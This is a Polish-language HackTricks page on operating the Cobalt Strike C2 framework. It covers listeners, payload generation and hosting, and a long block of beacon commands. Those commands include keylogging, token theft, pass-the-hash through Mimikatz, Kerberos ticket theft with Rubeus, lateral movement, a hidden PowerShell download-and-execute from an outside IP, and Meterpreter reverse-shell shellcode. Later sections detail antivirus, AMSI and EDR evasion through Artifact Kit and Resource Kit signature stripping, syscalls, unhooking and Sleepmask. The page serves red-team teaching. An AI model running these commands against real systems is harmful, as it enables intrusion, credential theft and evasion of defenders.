# Cobalt Strike

{{#include ../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="listeners"></span>Listenery

### <span class="translation-source-anchor" id="c2-listeners"></span>Listenery C2

`Cobalt Strike -> Listeners -> Add/Edit` — następnie możesz wybrać, gdzie nasłuchiwać, jakiego rodzaju beacona użyć (http, dns, smb...) i skonfigurować inne opcje.

### <span class="translation-source-anchor" id="peer2peer-listeners"></span>Listenery Peer2Peer

Beacony tych listenerów nie muszą komunikować się bezpośrednio z C2; mogą to robić za pośrednictwem innych beaconów.

`Cobalt Strike -> Listeners -> Add/Edit` — następnie musisz wybrać beacony TCP lub SMB.

* **Beacon TCP uruchomi listener na wybranym porcie**. Aby połączyć się z beaconem TCP, użyj polecenia `connect <ip> <port>` z innego beacona.
* **Beacon SMB będzie nasłuchiwać na potoku nazwanym o wybranej nazwie**. Aby połączyć się z beaconem SMB, użyj polecenia `link [target] [pipe]`.

### <span class="translation-source-anchor" id="generate--host-payloads"></span>Generowanie i hostowanie payloadów

#### <span class="translation-source-anchor" id="generate-payloads-in-files"></span>Generowanie payloadów w plikach

`Attacks -> Packages ->`

* **`HTMLApplication`** dla plików HTA
* **`MS Office Macro`** dla dokumentu Office z makrem
* **`Windows Executable`** dla pliku .exe, .dll lub pliku .exe usługi
* **`Windows Executable (S)`** dla **stageless** pliku .exe, .dll lub pliku .exe usługi (lepiej użyć wariantu stageless niż staged — pozostawia mniej IoC)

#### <span class="translation-source-anchor" id="generate--host-payloads-1"></span>Generowanie i hostowanie payloadów

`Attacks -> Web Drive-by -> Scripted Web Delivery (S)` — ta opcja wygeneruje skrypt lub plik wykonywalny służący do pobrania beacona z Cobalt Strike, w formatach takich jak bitsadmin, exe, powershell i python.

#### <span class="translation-source-anchor" id="host-payloads"></span>Hostowanie payloadów

Jeśli masz już plik, który chcesz udostępnić na serwerze WWW, przejdź do `Attacks -> Web Drive-by -> Host File`, a następnie wybierz plik do udostępnienia i konfigurację serwera WWW.

### <span class="translation-source-anchor" id="beacon-options"></span>Opcje beacona

<details>
<summary>Opcje i polecenia beacona</summary>

```bash
# Execute local .NET binary
execute-assembly </path/to/executable.exe>
# Note that to load assemblies larger than 1MB, the 'tasks_max_size' property of the malleable profile needs to be modified.

# Screenshots
printscreen    # Take a single screenshot via PrintScr method
screenshot     # Take a single screenshot
screenwatch    # Take periodic screenshots of desktop
## Go to View -> Screenshots to see them

# keylogger
keylogger [pid] [x86|x64]
## View > Keystrokes to see the keys pressed

# portscan
portscan [pid] [arch] [targets] [ports] [arp|icmp|none] [max connections] # Inject portscan action inside another process
portscan [targets] [ports] [arp|icmp|none] [max connections]

# Powershell
## Import Powershell module
powershell-import C:\path\to\PowerView.ps1
powershell-import /root/Tools/PowerSploit/Privesc/PowerUp.ps1
powershell <just write powershell cmd here> # Uses the highest supported PowerShell version (not OPSEC-friendly)
powerpick <cmdlet> <args> # This creates a sacrificial process specified by spawnto, and injects UnmanagedPowerShell into it for better opsec (not logging)
powerpick Invoke-PrivescAudit | fl
psinject <pid> <arch> <commandlet> <arguments> # This injects UnmanagedPowerShell into the specified process to run the PowerShell cmdlet.


# User impersonation
## Token generation with creds
make_token [DOMAIN\user] [password] #Create token to impersonate a user in the network
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token generated with make_token
## The use of make_token generates event 4624: An account was successfully logged on.  This event is very common in a Windows domain, but can be narrowed down by filtering on the Logon Type.  As mentioned above, it uses LOGON32_LOGON_NEW_CREDENTIALS which is type 9.

# UAC Bypass
elevate svc-exe <listener>
elevate uac-token-duplication <listener>
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"

## Steal token from pid
## Like make_token but stealing the token from a process
steal_token [pid] # Also, this is useful for network actions, not local actions
## From the API documentation we know that this logon type "allows the caller to clone its current token". This is why the Beacon output says Impersonated <current_username> - it's impersonating our own cloned token.
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token from steal_token

## Launch process with nwe credentials
spawnas [domain\username] [password] [listener] #Do it from a directory with read access like: cd C:\
## Like make_token, this will generate Windows event 4624: An account was successfully logged on but with a logon type of 2 (LOGON32_LOGON_INTERACTIVE).  It will detail the calling user (TargetUserName) and the impersonated user (TargetOutboundUserName).

## Inject into process
inject [pid] [x64|x86] [listener]
## From an OpSec point of view: Don't perform cross-platform injection unless you really have to (e.g. x86 -> x64 or x64 -> x86).

## Pass the hash
## This modification process requires patching of LSASS memory which is a high-risk action, requires local admin privileges and not all that viable if Protected Process Light (PPL) is enabled.
pth [pid] [arch] [DOMAIN\user] [NTLM hash]
pth [DOMAIN\user] [NTLM hash]

## Pass the hash through mimikatz
mimikatz sekurlsa::pth /user:<username> /domain:<DOMAIN> /ntlm:<NTLM HASH> /run:"powershell -w hidden"
## Without /run, Mimikatz spawns cmd.exe; an interactive desktop user may see the shell (SYSTEM sessions are not normally visible)
steal_token <pid> #Steal token from process created by mimikatz

## Pass the ticket
## Request a ticket
execute-assembly /root/Tools/SharpCollection/Seatbelt.exe -group=system
execute-assembly C:\path\Rubeus.exe asktgt /user:<username> /domain:<domain> /aes256:<aes_keys> /nowrap /opsec
## Create a new logon session to use with the new ticket (to not overwrite the compromised one)
make_token <domain>\<username> DummyPass
## Write the ticket on the attacker machine from a PowerShell session and load it
[System.IO.File]::WriteAllBytes("C:\Users\Administrator\Desktop\jkingTGT.kirbi", [System.Convert]::FromBase64String("[...ticket...]"))
kerberos_ticket_use C:\Users\Administrator\Desktop\jkingTGT.kirbi

## Pass the ticket from SYSTEM
## Generate a new process with the ticket
execute-assembly C:\path\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES KEY> /nowrap /opsec /createnetonly:C:\Windows\System32\cmd.exe
## Steal the token from that process
steal_token <pid>

## Extract ticket + Pass the ticket
### List tickets
execute-assembly C:\path\Rubeus.exe triage
### Dump an interesting ticket by LUID
execute-assembly C:\path\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
### Create new logon session, note luid and processid
execute-assembly C:\path\Rubeus.exe createnetonly /program:C:\Windows\System32\cmd.exe
### Insert ticket in generate logon session
execute-assembly C:\path\Rubeus.exe ptt /luid:0x92a8c /ticket:[...base64-ticket...]
### Finally, steal the token from that new process
steal_token <pid>

# Lateral Movement
## If a token was created it will be used
jump [method] [target] [listener]
## Methods:
## psexec                    x86   Use a service to run a Service EXE artifact
## psexec64                  x64   Use a service to run a Service EXE artifact
## psexec_psh                x86   Use a service to run a PowerShell one-liner
## winrm                     x86   Run a PowerShell script via WinRM
## winrm64                   x64   Run a PowerShell script via WinRM
## wmi_msbuild               x64   WMI lateral movement with an MSBuild inline C# task (OPSEC)


remote-exec [method] [target] [command] # remote-exec doesn't return output
## Methods:
## psexec                          Remote execute via Service Control Manager
## winrm                           Remote execute via WinRM (PowerShell)
## wmi                             Remote execute via WMI

## To execute a beacon with wmi (it isn't in the jump command) just upload the beacon and execute it
beacon> upload C:\Payloads\beacon-smb.exe
beacon> remote-exec wmi srv-1 C:\Windows\beacon-smb.exe


# Pass session to Metasploit - Through listener
## On the Metasploit host
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse_http
msf6 exploit(multi/handler) > set LHOST eth0
msf6 exploit(multi/handler) > set LPORT 8080
msf6 exploit(multi/handler) > exploit -j

## On cobalt: Listeners > Add and set the Payload to Foreign HTTP. Set the Host to 10.10.5.120, the Port to 8080 and click Save.
beacon> spawn metasploit
## You can only spawn x86 Meterpreter sessions with the foreign listener.

# Pass session to Metasploit - Through shellcode injection
## On metasploit host
msfvenom -p windows/x64/meterpreter_reverse_http LHOST=<IP> LPORT=<PORT> -f raw -o /tmp/msf.bin
## Run msfvenom and prepare the multi/handler listener

## Copy bin file to cobalt strike host
ps
shinject <pid> x64 C:\Payloads\msf.bin #Inject metasploit shellcode in a x64 process

# Pass metasploit session to cobalt strike
## Generate stageless Beacon shellcode: go to Attacks > Packages > Windows Executable (S), select the listener, choose Raw output, and enable the x64 payload.
## Use post/windows/manage/shellcode_inject in metasploit to inject the generated cobalt srike shellcode


# Pivoting
## Open a socks proxy in the teamserver
beacon> socks 1080

# SSH connection
beacon> ssh 10.10.17.12:22 username password
```

</details>

### <span class="translation-source-anchor" id="custom-implants--linux-beacons"></span>Niestandardowe implanty / Linux Beacons

- Niestandardowy agent musi jedynie obsługiwać protokół HTTP/S serwera Cobalt Strike Team Server (domyślny profil malleable C2), aby się zarejestrować, zgłaszać do serwera i odbierać zadania. Zaimplementuj te same identyfikatory URI, nagłówki i szyfrowanie metadanych zdefiniowane w profilu, aby korzystać z interfejsu Cobalt Strike do przydzielania zadań i odbierania wyników.<sup>[[1]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>
- Aggressor Script (np. `CustomBeacon.cna`) może opakować generowanie payloadów dla beacona działającego poza systemem Windows, dzięki czemu operatorzy mogą wybrać listener i tworzyć payloady ELF bezpośrednio z interfejsu graficznego.
- Przykładowe handlery zadań dla systemu Linux udostępniane serwerowi Team Server: `sleep`, `cd`, `pwd`, `shell` (wykonywanie dowolnych poleceń), `ls`, `upload`, `download` i `exit`. Odpowiadają one identyfikatorom zadań oczekiwanym przez Team Server i muszą zostać zaimplementowane po stronie serwera, aby zwracać wyniki we właściwym formacie.
- Obsługę BOF w systemie Linux można dodać, ładując Beacon Object Files wewnątrz procesu za pomocą [ELFLoader firmy TrustedSec](https://github.com/trustedsec/ELFLoader) (obsługuje również BOF-y w stylu Outflank). Pozwala to uruchamiać modułowe działania po uzyskaniu dostępu w kontekście implantu i z jego uprawnieniami, bez tworzenia nowych procesów.<sup>[[2]](#references)[[3]](#references)</sup>
  Informacje o formatach loaderów w systemie Linux i ograniczeniach związanych z granicami procesów, wraz z osobnym przykładem przydzielania zadań BOF, znajdziesz w sekcji [Formaty loaderów BOF w systemie Linux i granice procesów](../linux-hardening/post-exploitation/linux-fileless-execution.md#linux-bof-loader-formats-and-process-boundaries).
- Umieść handler SOCKS w niestandardowym beaconie, aby zachować możliwości pivotingu dostępne w Windows Beacons: gdy operator uruchomi `socks <port>`, implant powinien otworzyć lokalne proxy, przez które narzędzia operatora będą kierowane z przejętego hosta z systemem Linux do sieci wewnętrznych.

## Opsec

### Execute-Assembly

Polecenie **`execute-assembly`** wykorzystuje **proces jednorazowy**, do którego za pomocą zdalnej iniekcji procesu wstrzykuje wskazany program i go wykonuje. Jest to bardzo łatwe do wykrycia, ponieważ iniekcja do procesu wymaga użycia określonych interfejsów API systemu Windows, które monitoruje każdy EDR. Istnieją jednak niestandardowe narzędzia umożliwiające załadowanie kodu w tym samym procesie:

- [https://github.com/anthemtotheego/InlineExecute-Assembly](https://github.com/anthemtotheego/InlineExecute-Assembly)
- [https://github.com/kyleavery/inject-assembly](https://github.com/kyleavery/inject-assembly)
- W Cobalt Strike można również używać BOF-ów (Beacon Object Files): [https://github.com/CCob/BOF.NET](https://github.com/CCob/BOF.NET)

Skrypt Aggressor `https://github.com/outflanknl/HelpColor` utworzy w Cobalt Strike polecenie `helpx`, które oznaczy polecenia kolorami: zielonym, jeśli są to BOF-y; żółtym, jeśli są to polecenia typu Frok&Run lub podobne; oraz czerwonym, jeśli są to polecenia typu ProcessExecution, polecenia wykonujące iniekcję lub podobne. Pomaga to rozpoznać, które polecenia trudniej wykryć.

### <span class="translation-source-anchor" id="modern-in-process-post-execution"></span>Nowoczesne metody wykonywania działań po eksploatacji wewnątrz procesu

Najnowsze wersje oferują dwie alternatywy na wypadek, gdy klasyczny COFF BOF jest zbyt ograniczony:

- **Beacon Interpreter** kompiluje kod C na serwerze Team Server do pośredniego kodu bajtowego i wykonuje go w maszynie wirtualnej wbudowanej w Beacon. Kod bajtowy pozostaje danymi, a nie natywnym kodem wykonywalnym, dzięki czemu nie trzeba przydzielać dodatkowej pamięci wykonywalnej ani zmieniać jej uprawnień z RW na RX, co zwykle jest wymagane do załadowania BOF-a. Skrypty mogą importować Beacon API i deklarować prototypy Dynamic Function Resolution (DFR) w stylu BOF.
- **BOF-PE** ładuje kompletny plik EXE lub DLL w bieżącym procesie Beacon. Ten format obsługuje standardowe importy PE, obsługę wyjątków, bardziej rozbudowane funkcje C++ i biblioteki zewnętrzne, zachowując dostęp do Beacon API. Jest bardziej zasobożerny niż niewielki COFF BOF, więc wybieraj go tylko wtedy, gdy dodatkowe możliwości środowiska wykonawczego są przydatne.

```bash
# Compile a C script on the Team Server and execute its bytecode
beacon-interpreter /path/to/script.c

# Execute a BOF-PE in the current Beacon
inline-execute-pe /path/to/tool.x64.exe
```

Mechanizmy te ograniczają sygnały związane z loaderem, ale nie telemetrię generowaną przez działania skryptu ani wywołania Windows API.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="act-as-the-user"></span>Działaj jak użytkownik

Możesz sprawdzić zdarzenia za pomocą `Seatbelt.exe LogonEvents ExplicitLogonEvents PoweredOnEvents`:

- Security EID 4624 - Sprawdź wszystkie logowania interaktywne, aby ustalić typowe godziny aktywności.
- System EID 12,13 - Sprawdź częstotliwość wyłączeń, uruchomień i przejść w stan uśpienia.
- Security EID 4624/4625 - Sprawdź przychodzące udane i nieudane próby uwierzytelnienia NTLM.
- Security EID 4648 - To zdarzenie powstaje, gdy do logowania używane są poświadczenia w postaci zwykłego tekstu. Jeśli wygenerował je proces, plik wykonywalny może zawierać poświadczenia w postaci zwykłego tekstu w pliku konfiguracyjnym lub w kodzie.

Podczas korzystania z `jump` w Cobalt Strike lepiej użyć metody `wmi_msbuild`, aby nowy proces wyglądał bardziej wiarygodnie.

### <span class="translation-source-anchor" id="use-computer-accounts"></span>Używaj kont komputerów

Obrońcy często sprawdzają nietypowe zachowania użytkowników, ale **wykluczają z monitorowania konta usługowe i konta komputerów, takie jak `*$`**. Możesz użyć tych kont do przemieszczania się w sieci lub eskalacji uprawnień.

### <span class="translation-source-anchor" id="use-stageless-payloads"></span>Używaj payloadów stageless

Payloady stageless generują mniej sygnałów niż payloady staged, ponieważ nie muszą pobierać drugiego etapu z serwera C2. Oznacza to, że po nawiązaniu początkowego połączenia nie generują dalszego ruchu sieciowego, przez co rzadziej są wykrywane przez mechanizmy ochrony oparte na analizie sieci.

### <span class="translation-source-anchor" id="tokens--token-store"></span>Tokeny i magazyn tokenów

Zachowaj ostrożność podczas kradzieży lub generowania tokenów, ponieważ EDR może wyliczyć tokeny wątków i wykryć w procesie **token należący do innego użytkownika**, a nawet token SYSTEM.

Pozwala to przechowywać tokeny **osobno dla każdego Beacona**, dzięki czemu nie trzeba wielokrotnie kraść tego samego tokenu. Jest to przydatne podczas przemieszczania się w sieci lub gdy skradzionego tokenu trzeba użyć wiele razy:

- `token-store steal <pid>`
- `token-store steal-and-use <pid>`
- token-store show
- `token-store use <id>`
- `token-store remove <id>`
- token-store remove-all

Podczas przemieszczania się w sieci zwykle lepiej **ukraść token niż wygenerować nowy** lub przeprowadzić atak pass-the-hash.

### Guardrails

Cobalt Strike ma funkcję o nazwie **Guardrails**, która pomaga zapobiegać użyciu określonych poleceń lub wykonaniu działań mogących zostać wykrytych przez obrońców. Guardrails można skonfigurować tak, aby blokowała określone polecenia, takie jak `make_token`, `jump`, `remote-exec` i inne często używane do przemieszczania się w sieci lub eskalacji uprawnień.

Ponadto repozytorium [https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks](https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks) zawiera również kontrole i pomysły, które warto rozważyć przed uruchomieniem payloadu.

### <span class="translation-source-anchor" id="tickets-encryption"></span>Szyfrowanie biletów

W środowisku AD zwracaj uwagę na szyfrowanie biletów. Domyślnie niektóre narzędzia używają szyfrowania RC4 dla biletów Kerberos, które jest mniej bezpieczne niż AES, podczas gdy aktualne środowiska domyślnie używają AES. Mogą to wykryć obrońcy monitorujący użycie słabych algorytmów szyfrowania.

### <span class="translation-source-anchor" id="avoid-defaults"></span>Unikaj ustawień domyślnych

W Cobalt Strike potoki SMB mają domyślnie nazwy `msagent_####` i `"status_####`. Zmień te nazwy. Nazwy istniejących potoków można sprawdzić z poziomu Cobalt Strike poleceniem: `ls \\.\pipe\`

Ponadto w sesjach SSH tworzony jest potok o nazwie `\\.\pipe\postex_ssh_####`. Zmień ją za pomocą `set ssh_pipename "<new_name>";`.

Również w atakach post-exploitation nazwy potoków `\\.\pipe\postex_####` można zmienić za pomocą `set pipename "<new_name>"`.

W profilach Cobalt Strike możesz również zmienić takie ustawienia jak:

- Unikanie używania `rwx`
- Sposób działania wstrzykiwania do procesów (w tym używane API) w bloku `process-inject {...}`
- Sposób działania mechanizmu „fork and run” w bloku `post-ex {…}`
- Czas uśpienia
- Maksymalny rozmiar plików binarnych ładowanych do pamięci
- Ślad w pamięci i zawartość DLL w bloku `stage {...}`
- Ruch sieciowy

### <span class="translation-source-anchor" id="sleepmask-and-beacongate"></span>Sleepmask i BeaconGate

Sleepmask przekształca Beacona oraz śledzone przez niego alokacje na stercie, gdy pozostaje on nieaktywny, a następnie przywraca je na czas wykonywania zadań. Bieżące wersje zapewniają domyślną implementację utrudniającą wykrycie, ale niestandardowe BOF-y Sleepmask pozostają przydatne, gdy wymagania dotyczące układu pamięci, alokacji lub stosu wywołań są inne. Od wersji 4.13 domyślna implementacja Sleepmask fałszuje również adres powrotu dla API, których wywołania są przekazywane przez BeaconGate.<sup>[[8]](#references)</sup>

**BeaconGate** rozszerza ten mechanizm poza `Sleep`: wybrane wywołania WinAPI są reprezentowane jako struktury `FUNCTION_CALL` i przekazywane do BOF-a Sleepmask, który może maskować Beacona podczas wykonywania wywołania. Profil może obejmować bramkowaniem grupę (`Comms`, `Core`, `Cleanup` lub `All`) albo tylko poszczególne API:<sup>[[9]](#references)</sup>

```text
stage {
    set sleep_mask "true";
    set syscall_method "Indirect";

    beacon_gate {
        VirtualAlloc;       # Routed through BeaconGate
        VirtualAllocEx;
        InternetConnectA;
    }
}
```

W przypadku API wymienionego w `beacon_gate` bramka ma pierwszeństwo przed `syscall_method`; interfejsy API, których nie wymieniono, nadal mogą korzystać ze skonfigurowanej metody wywołań systemowych. `beacon_gate disable` i `beacon_gate enable` włączają i wyłączają tę funkcję podczas działania. Nie włączaj `All` bez zastanowienia: polecenia takie jak `ps` wielokrotnie wywołują `OpenProcess`/`CloseHandle`, co może spowodować skok użycia procesora, gdy każde wywołanie maskuje i odmaskowuje Beacona. Sleepmask-VS udostępnia symulowany stan Beacon/Sleepmask do debugowania niestandardowych bramek bez konieczności wielokrotnego testowania ich za pomocą aktywnego implantu.<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="noisy-proc-injections"></span>Głośne wstrzykiwanie kodu do procesów

Wstrzykiwanie kodu do procesu jest zwykle bardzo głośne, ponieważ **zwykłe procesy zazwyczaj tego nie robią, a liczba sposobów wykonania tej operacji jest bardzo ograniczona**. Dlatego systemy wykrywania oparte na analizie zachowania mogą ją wykryć. Ponadto mogą ją wykryć systemy EDR skanujące sieć w poszukiwaniu **wątków zawierających kod, którego nie ma na dysku** (choć jest to częste w procesach takich jak przeglądarki korzystające z JIT). Przykład: [https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2](https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2)

### <span class="translation-source-anchor" id="spawnas--pid-and-ppid-relationships"></span>Spawnas | Relacje między PID a PPID

Podczas uruchamiania nowego procesu ważne jest **zachowanie typowej relacji rodzic–dziecko** między procesami, aby uniknąć wykrycia. Jeśli svchost.exec uruchamia iexplorer.exe, będzie to wyglądać podejrzanie, ponieważ w normalnym środowisku Windows svchost.exe nie jest procesem nadrzędnym dla iexplorer.exe.

Gdy w Cobalt Strike uruchamiany jest nowy Beacon, domyślnie tworzony jest proces korzystający z **`rundll32.exe`**, aby uruchomić nowy listener. Nie jest to zbyt dyskretne i systemy EDR mogą to łatwo wykryć. Ponadto `rundll32.exe` jest uruchamiany bez żadnych argumentów, co czyni go jeszcze bardziej podejrzanym.

Za pomocą poniższego polecenia Cobalt Strike można wskazać inny proces, w którym ma zostać uruchomiony nowy Beacon, co utrudnia jego wykrycie:

```bash
spawnto x86 svchost.exe
```

Możesz też zmienić te ustawienia **`spawnto_x86` and `spawnto_x64`** w profilu.

### <span class="translation-source-anchor" id="proxying-attackers-traffic"></span>Przekierowywanie ruchu atakujących

Atakujący czasami muszą uruchamiać narzędzia lokalnie, nawet na maszynach z Linuksem, i kierować do nich ruch ofiar (np. w celu przeprowadzenia ataku NTLM relay).

Ponadto przy ataku pass-the-hash lub pass-the-ticket czasami trudniej zostać wykrytym, jeśli atakujący **doda hash lub ticket do własnego procesu LSASS** lokalnie, a następnie użyje go do pivotingu, zamiast modyfikować proces LSASS na maszynie ofiary.

Trzeba jednak **uważać na generowany ruch**, ponieważ proces backdoora może wysyłać nietypowy ruch (Kerberos?). Można w tym celu przejść do procesu przeglądarki, choć wstrzyknięcie się do procesu również może zostać wykryte, więc warto przemyśleć, jak zrobić to w sposób trudny do wykrycia.


### <span class="translation-source-anchor" id="avoiding-avs"></span>Unikanie programów antywirusowych

#### <span class="translation-source-anchor" id="avamsietw-bypass"></span>Omijanie AV/AMSI/ETW

Zapoznaj się z tą stroną:


{{#ref}}
av-bypass.md
{{#endref}}


#### Artifact Kit

Zwykle w `/opt/cobaltstrike/artifact-kit` można znaleźć kod i wstępnie skompilowane szablony (w `/src-common`) ładunków, których Cobalt Strike używa do generowania binarnych beaconów.

Używając [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck) z wygenerowanym backdoorem (lub tylko ze skompilowanym szablonem), można ustalić, co powoduje reakcję programu Defender. Zwykle jest to ciąg znaków. Wystarczy więc zmodyfikować kod generujący backdoora tak, aby ten ciąg nie pojawiał się w końcowym pliku binarnym.

Po zmodyfikowaniu kodu uruchom `./build.sh` z tego samego katalogu i skopiuj folder `dist-pipe/` do klienta Windows, do `C:\Tools\cobaltstrike\ArtifactKit`.

```
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .
```

Nie zapomnij załadować skryptu `dist-pipe\artifact.cna`, aby wskazać Cobalt Strike, że ma używać wybranych przez nas zasobów z dysku, a nie tych już załadowanych.

#### Resource Kit

Folder ResourceKit zawiera szablony payloadów Cobalt Strike opartych na skryptach, w tym PowerShell, VBA i HTA.

Używając [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck) z tymi szablonami, możesz ustalić, co nie podoba się mechanizmowi ochrony (w tym przypadku AMSI), i to zmodyfikować:

```
.\ThreatCheck.exe -e AMSI -f .\cobaltstrike\ResourceKit\template.x64.ps1
```

Modyfikując wykrywane linie, można wygenerować szablon, który nie zostanie wykryty.

Nie zapomnij załadować agresywnego skryptu `ResourceKit\resources.cna`, aby Cobalt Strike używał wybranych przez nas zasobów z dysku, a nie tych już załadowanych.

#### <span class="translation-source-anchor" id="function-hooks--syscall"></span>Hooki funkcji | Syscall

Hookowanie funkcji to bardzo powszechna metoda wykrywania złośliwej aktywności przez systemy EDR. Cobalt Strike pozwala ominąć te hooki przez użycie **syscalli** zamiast standardowych wywołań Windows API przy ustawieniu **`None`**, użycie wersji funkcji `Nt*` przy ustawieniu **`Direct`** albo przeskoczenie funkcji `Nt*` przy ustawieniu **`Indirect`** w profilu malleable. W zależności od systemu jedna z tych opcji może być mniej wykrywalna od pozostałych.

Można to ustawić w profilu lub za pomocą polecenia **`syscall-method`**

 Może to jednak również generować dużo sygnałów wykrywalnych przez systemy obronne.

Jedną z opcji udostępnianych przez Cobalt Strike do omijania hooków funkcji jest usunięcie ich za pomocą: [**unhook-bof**](https://github.com/Cobalt-Strike/unhook-bof).

Można też sprawdzić, które funkcje mają założone hooki, za pomocą [**https://github.com/Mr-Un1k0d3r/EDRs**](https://github.com/Mr-Un1k0d3r/EDRs) lub [**https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector**](https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector)




<details>
<summary>Różne polecenia Cobalt Strike</summary>

```bash
cd C:\Tools\neo4j\bin
neo4j.bat console
http://localhost:7474/ --> Change password
execute-assembly C:\Tools\SharpHound3\SharpHound3\bin\Debug\SharpHound.exe -c All -d DOMAIN.LOCAL



# Change powershell
C:\Tools\cobaltstrike\ResourceKit
template.x64.ps1
# Change $var_code -> $polop
# $x --> $ar
cobalt strike --> script manager --> Load --> Cargar C:\Tools\cobaltstrike\ResourceKit\resources.cna

#artifact kit
cd  C:\Tools\cobaltstrike\ArtifactKit
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .


```

</details>



## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Cobalt Strike Linux Beacon (PoC niestandardowego implantu)](https://github.com/EricEsquivel/CobaltStrike-Linux-Beacon)
- [2] [TrustedSec ELFLoader i BOF-y dla Linuksa](https://github.com/trustedsec/ELFLoader)
- [3] [Szablon BOF dla nix od Outflank](https://github.com/outflanknl/nix_bof_template)
- [4] [Analiza szyfrowania metadanych Cobalt Strike przeprowadzona przez Unit42](https://unit42.paloaltonetworks.com/cobalt-strike-metadata-encryption-decryption/)
- [5] [Dziennik SANS ISC o ruchu Cobalt Strike](https://isc.sans.edu/diary/27968)
- [6] [cs-decrypt-metadata-py](https://blog.didierstevens.com/2021/10/22/new-tool-cs-decrypt-metadata-py/)
- [7] [SentinelOne CobaltStrikeParser](https://github.com/Sentinel-One/CobaltStrikeParser)
- [8] [Cobalt Strike 4.13: Zagubieni w tłumaczeniu](https://www.cobaltstrike.com/blog/cobalt-strike-413-lost-in-translation)
- [9] [Cobalt Strike 4.10: Przez BeaconGate](https://www.cobaltstrike.com/blog/cobalt-strike-410-through-the-beacongate?p=6046)
{{#include ../banners/hacktricks-training.md}}
